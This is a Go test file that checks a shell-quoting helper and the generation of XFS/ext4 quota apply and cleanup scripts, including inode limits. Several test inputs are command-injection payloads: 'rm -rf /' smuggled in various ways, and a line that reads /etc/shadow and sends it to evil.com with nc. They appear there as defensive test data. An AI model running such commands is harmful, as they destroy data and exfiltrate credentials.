package app

import (
	"strings"
	"testing"
)

func TestShellQuote(t *testing.T) {
	tests := map[string]struct {
		input    string
		expected string
	}{
		"simple path": {
			input:    "/var/openebs/local",
			expected: "'/var/openebs/local'",
		},
		"empty string": {
			input:    "",
			expected: "''",
		},
		"string with spaces": {
			input:    "/var/my path/local",
			expected: "'/var/my path/local'",
		},
		"string with double quotes": {
			input:    `/var/"openebs"/local`,
			expected: `'/var/"openebs"/local'`,
		},
		"string with single quote": {
			input:    "/var/open'ebs/local",
			expected: "'/var/open'\"'\"'ebs/local'",
		},
		"command injection via double quotes": {
			input:    `"; rm -rf / #`,
			expected: `'"; rm -rf / #'`,
		},
		"command injection via backticks": {
			input:    "`rm -rf /`",
			expected: "'`rm -rf /`'",
		},
		"command injection via dollar expansion": {
			input:    "$(rm -rf /)",
			expected: "'$(rm -rf /)'",
		},
		"command injection via single quote breakout": {
			input:    "'; rm -rf / '",
			expected: "''\"'\"'; rm -rf / '\"'\"''",
		},
		"newline injection": {
			input:    "/var/openebs\n; rm -rf /",
			expected: "'/var/openebs\n; rm -rf /'",
		},
		"semicolon and pipe": {
			input:    "/path; cat /etc/shadow | nc evil.com 1234",
			expected: "'/path; cat /etc/shadow | nc evil.com 1234'",
		},
	}

	for name, tc := range tests {
		t.Run(name, func(t *testing.T) {
			got := shellQuote(tc.input)
			if got != tc.expected {
				t.Errorf("shellQuote(%q) = %q, want %q", tc.input, got, tc.expected)
			}
		})
	}
}

func TestGenerateQuotaApplyScript_UsesShellQuoting(t *testing.T) {
	cfg := QuotaScriptConfig{
		ParentDir:      "/var/openebs/local",
		VolumeDir:      "pvc-abc123",
		SoftLimitGrace: "1024k",
		HardLimitGrace: "2048k",
		HostPathPrefix: "",
	}

	script := GenerateQuotaApplyScript(cfg)

	// Verify that values are single-quoted, not double-quoted
	if !strings.Contains(script, "PARENT_PATH='/var/openebs/local'") {
		t.Errorf("expected single-quoted PARENT_PATH, got:\n%s", script)
	}
	if !strings.Contains(script, "VOLUME_PATH='/var/openebs/local/pvc-abc123'") {
		t.Errorf("expected single-quoted VOLUME_PATH, got:\n%s", script)
	}
	if !strings.Contains(script, "XFS_SOFT='1024k'") {
		t.Errorf("expected single-quoted XFS_SOFT, got:\n%s", script)
	}
}

func TestGenerateQuotaCleanupScript_UsesShellQuoting(t *testing.T) {
	cfg := QuotaScriptConfig{
		ParentDir:      "/var/openebs/local",
		VolumeDir:      "pvc-abc123",
		HostPathPrefix: "/host",
	}

	script := GenerateQuotaCleanupScript(cfg)

	// With HostPathPrefix, paths should be prefixed
	if !strings.Contains(script, "PARENT_PATH='/host/var/openebs/local'") {
		t.Errorf("expected single-quoted prefixed PARENT_PATH, got:\n%s", script)
	}
	if !strings.Contains(script, "VOLUME_PATH='/host/var/openebs/local/pvc-abc123'") {
		t.Errorf("expected single-quoted prefixed VOLUME_PATH, got:\n%s", script)
	}
}

func TestGenerateQuotaCleanupScript_InjectionAttempt(t *testing.T) {
	// Simulate a malicious BasePath that made it past other checks
	cfg := QuotaScriptConfig{
		ParentDir:      "'; rm -rf / #",
		VolumeDir:      "pvc-abc123",
		HostPathPrefix: "",
	}

	script := GenerateQuotaCleanupScript(cfg)

	// The malicious content should be safely contained in single quotes.
	// It must NOT appear as unquoted shell syntax.
	if strings.Contains(script, "PARENT_PATH=';") {
		t.Errorf("injection not neutralized — malicious content escaped quotes:\n%s", script)
	}
	// The single-quote in the payload should be escaped
	if !strings.Contains(script, `'"'"'`) {
		t.Errorf("expected single-quote escaping in output:\n%s", script)
	}
}

// The XFS and ext4 commands always carry the inode columns, so a project that
// only has a block limit keeps meaning "unlimited inodes" explicitly.
func TestQuotaApplyScriptWritesInodeLimitsEvenWhenUnset(t *testing.T) {
	script := GenerateQuotaApplyScript(QuotaScriptConfig{
		ParentDir:      "/var/openebs/local",
		VolumeDir:      "pvc-1234",
		SoftLimitGrace: "1024k",
		HardLimitGrace: "1024k",
	})

	if !strings.Contains(script, "isoft=$XFS_ISOFT ihard=$XFS_IHARD") {
		t.Errorf("xfs quota command does not set inode limits:\n%s", script)
	}
	if !strings.Contains(script, `setquota -P $PID $EXT_SOFT $EXT_HARD $EXT_ISOFT $EXT_IHARD`) {
		t.Errorf("ext4 quota command does not set inode limits:\n%s", script)
	}
	if !strings.Contains(script, "XFS_ISOFT='0'") || !strings.Contains(script, "EXT_IHARD='0'") {
		t.Errorf("unset inode limits should default to 0:\n%s", script)
	}
}

func TestQuotaApplyScriptUsesConfiguredInodeLimits(t *testing.T) {
	script := GenerateQuotaApplyScript(QuotaScriptConfig{
		ParentDir:      "/var/openebs/local",
		VolumeDir:      "pvc-1234",
		SoftLimitGrace: "1024k",
		HardLimitGrace: "1024k",
		InodeSoftLimit: "320000",
		InodeHardLimit: "400000",
	})

	if !strings.Contains(script, "XFS_ISOFT='320000'") || !strings.Contains(script, "XFS_IHARD='400000'") {
		t.Errorf("configured inode limits are missing from the script:\n%s", script)
	}
	if !strings.Contains(script, "EXT_ISOFT='320000'") || !strings.Contains(script, "EXT_IHARD='400000'") {
		t.Errorf("configured inode limits are missing from the ext4 variables:\n%s", script)
	}
}

func TestQuotaCleanupScriptResetsInodeLimits(t *testing.T) {
	script := GenerateQuotaCleanupScript(QuotaScriptConfig{
		ParentDir: "/var/openebs/local",
		VolumeDir: "pvc-1234",
	})

	if !strings.Contains(script, "bsoft=0 bhard=0 isoft=0 ihard=0") {
		t.Errorf("cleanup does not reset the inode limits:\n%s", script)
	}
}
